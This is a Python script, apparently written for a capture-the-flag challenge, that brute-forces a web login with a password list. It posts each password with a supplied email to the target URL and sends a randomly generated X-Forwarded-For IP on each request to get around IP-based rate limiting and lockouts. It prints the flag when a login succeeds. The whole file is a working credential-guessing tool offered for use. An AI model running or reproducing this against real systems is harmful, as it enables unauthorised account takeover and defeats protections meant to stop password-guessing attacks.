

import requests
import random


target_url = input('Enter the target url: ')
email = input('Enter email: ')
password_list = 'password.txt'


#A function for generating random IPs using random module.
def ip_spoofing():
    A = random.randint(11, 126)
    B = random.randint(1, 254)
    C=  random.randint(1, 254)
    D = random.randint(1, 254)
    return f"{A}.{B}.{C}.{D}"


def login_attempts(): #a function to make multiple login attempts

    #use open() function to open password_list
    with open('password.txt', 'r') as passwords:
        for line in passwords: 
            pwd = line.strip()  #the final cleaned password



        #rotate the fake IPs
            spoofed_ip = ip_spoofing()  #store the fake IPs here
            headers = {  #header for XFF
                'X-Forwarded-For': spoofed_ip, 
                'Content-Type': 'application/json'
            }

            data = {  #form data
                'email': email,
                'password': pwd
            }
            response = requests.post(target_url, headers=headers, json=data, timeout=10) #post request
            print(f"[{spoofed_ip}] Status: {response.status_code}, Password: {pwd}")

            #use if to filter for the flag
            response_json = response.json()  #turn and store response into json
            if response_json['success'] is True:  #check if key called success exists
                print(response_json['flag'])
                break

login_attempts() #start attack by calling login_attempts function
